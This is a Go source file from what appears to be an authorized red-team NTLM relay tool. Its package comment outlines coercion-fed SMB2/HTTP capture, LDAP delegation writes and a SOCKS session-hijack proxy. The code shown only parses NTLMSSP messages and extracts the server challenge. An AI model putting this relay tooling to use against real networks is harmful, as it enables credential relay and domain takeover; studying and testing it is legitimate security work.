// Package relay implements an in-memory NTLM relay for authorized red-team use
// (adapting the NTLM-relay → SOCKS session-hijack technique to Raccoon's Den).
//
// SCOPE: the token layer, a transport-agnostic relay state machine, two relay
// TARGETS — an HTTP(S) client (with the IIS kernel-mode-auth probe-first
// workaround) and an LDAP(S) client (SASL GSS-SPNEGO bind → RBCD write,
// ldap_target.go) — rogue HTTP *and* SMB2 capture front-ends (the SMB2
// front-end is the vector real coercion — PetitPotam/PrinterBug/DFSCoerce —
// produces; see smb2_capture.go), a minimal SPNEGO codec (spnego.go), a SOCKS5
// session-hijack proxy, and a local TLS MITM of the operator's OWN browser for
// HTTPS-target browsing (mitm.go). All of it is exercised end-to-end by pure-Go
// tests (in-process victim + target); no external dependency, no cgo. Both
// front-ends feed the SAME RelaySession.
//
// DOCUMENTED REST-GAPS (honesty contract — NOT built here, NOT claimed):
//   - Windows-client SMB interop: the SMB2 front-end advertises only SMB 2.0.2
//     with a minimal NEGOTIATE and no negotiate contexts / signing / SMB3
//     encryption — clients that require those defeat it. Verifiable only in the
//     detonation lab (see smb2_capture.go for the full SMB2 rest-gap list).
//   - LDAP relay: needs LDAP signing / channel binding (LDAPS+CBT) NOT enforced
//     on the DC — a hardened DC rejects the unsigned relayed bind (the LDAP
//     analogue of EPA). The live-DC bind + msDS-AllowedToActOnBehalfOf write are
//     lab-only; Shadow-Credentials (msDS-KeyCredentialLink) is NOT implemented
//     (needs an attacker key pair + KeyCredential blob). See ldap_target.go.
//   - Kerberos, WCF, and RAW capture servers.
//   - The browser MITM (mitm.go) is a LOCAL intercept of the operator's own TLS,
//     NOT a trust bypass: the operator must import the ephemeral CA; cert-pinned
//     / HSTS-preloaded apps refuse it regardless.
//   - EPA / channel binding is NOT bypassed and cannot be: a target that enforces
//     Extended Protection defeats this relay by design.
//   - REAL-WORLD verification against Windows targets requires the detonation lab;
//     the Go tests validate the relay plumbing/state machine, not Windows interop.
//
// AUTHORIZED USE ONLY. NTLM relay is an active attack against live systems.
package relay

import (
	"encoding/binary"
	"errors"
	"fmt"
)

// ntlmSignature is the 8-byte NTLMSSP magic that prefixes every NTLM message.
var ntlmSignature = []byte("NTLMSSP\x00")

// NTLM message types (the uint32 little-endian dword at offset 8).
const (
	MsgNegotiate    uint32 = 1 // Type 1: client → server, capabilities
	MsgChallenge    uint32 = 2 // Type 2: server → client, carries the 8-byte challenge
	MsgAuthenticate uint32 = 3 // Type 3: client → server, the response
)

// serverChallengeOffset is where the 8-byte server challenge sits inside a
// Type-2 CHALLENGE message: signature(8) + type(4) + targetNameFields(8) +
// negotiateFlags(4) = 24.
const serverChallengeOffset = 24

var (
	// ErrNotNTLM is returned when a blob does not carry the NTLMSSP signature.
	ErrNotNTLM = errors.New("relay: not an NTLMSSP message")
	// ErrShortMessage is returned when a blob is too short to classify.
	ErrShortMessage = errors.New("relay: NTLMSSP message too short")
)

// IsNTLMSSP reports whether b begins with the NTLMSSP signature.
func IsNTLMSSP(b []byte) bool {
	return len(b) >= len(ntlmSignature) && string(b[:len(ntlmSignature)]) == string(ntlmSignature)
}

// MessageType classifies an NTLMSSP blob (1/2/3). The relay forwards blobs
// opaquely; this is used only to validate handshake ordering and for logging.
func MessageType(b []byte) (uint32, error) {
	if len(b) < 12 {
		return 0, ErrShortMessage
	}
	if !IsNTLMSSP(b) {
		return 0, ErrNotNTLM
	}
	return binary.LittleEndian.Uint32(b[8:12]), nil
}

// ServerChallenge extracts the 8-byte challenge from a Type-2 message. Used for
// logging/detection correlation (the same challenge appears on both legs of a
// relay) and by the future SMB2 front-end; the HTTP path forwards the whole
// Type-2 blob unchanged, so it does not depend on this.
func ServerChallenge(type2 []byte) ([8]byte, error) {
	var c [8]byte
	mt, err := MessageType(type2)
	if err != nil {
		return c, err
	}
	if mt != MsgChallenge {
		return c, fmt.Errorf("relay: message type %d is not a CHALLENGE", mt)
	}
	if len(type2) < serverChallengeOffset+8 {
		return c, ErrShortMessage
	}
	copy(c[:], type2[serverChallengeOffset:serverChallengeOffset+8])
	return c, nil
}

// classifyExpect validates that a blob is the NTLM message type the state
// machine expects next, returning a descriptive error otherwise.
func classifyExpect(b []byte, want uint32) error {
	mt, err := MessageType(b)
	if err != nil {
		return err
	}
	if mt != want {
		return fmt.Errorf("relay: expected NTLM message type %d, got %d", want, mt)
	}
	return nil
}
